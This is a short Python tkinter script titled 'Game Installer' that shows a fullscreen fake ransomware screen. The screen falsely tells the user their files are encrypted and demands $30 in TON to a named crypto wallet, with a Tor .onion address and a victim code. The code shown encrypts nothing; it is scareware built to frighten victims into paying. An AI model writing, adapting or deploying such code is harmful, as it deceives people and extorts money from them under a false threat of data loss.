import tkinter as tk
import time

def slow_print(text, label, delay=0.05):
    label.config(text="")
    for char in text:
        label.config(text=label.cget("text") + char)
        label.update()
        time.sleep(delay)

root = tk.Tk()
root.attributes('-fullscreen', True)
root.configure(bg="black")
root.title("Game Installer")


BRIGHT_RED = "#FF5555"
label = tk.Label(root, text="", fg=BRIGHT_RED, bg="black", font=("Consolas", 12), anchor="nw", justify="left")
label.pack(anchor="nw", padx=10, pady=10)

root.after(100, lambda: slow_print(" Goops, your files have been encrypted.\n\n If you are reading this message your system has been compromised.\n All your important files, documents, photos, videos, databases, and other data are no longer accessible.\n\n This is the result of a serious security problem.\n Do not try to fix it on your own. Nothing will help.\n\n Only we have the private key that can decrypt your files.\n\n To recover your data:\n\n 1. Go on this website (Needed Tor Browser, you can download on torproject.org): ajg3uiwk1nsjwo.onion\n 2. Send $30 in TON on this crypto wallet: UQA8Vj71AsajVy9R0OVPrHiJy2XIqZ4bnwahPMyHXyJoa9gA\n 3. Leave your email and this code: jfydk-alksi-fjeie-slals-ruask-djewm-ueiqq-oekmd-krsie.\n\n If we will get your transaction, we will send the code on email, which decrypting your files.\n\n\n\n\n\n", label, 0.01))
root.mainloop()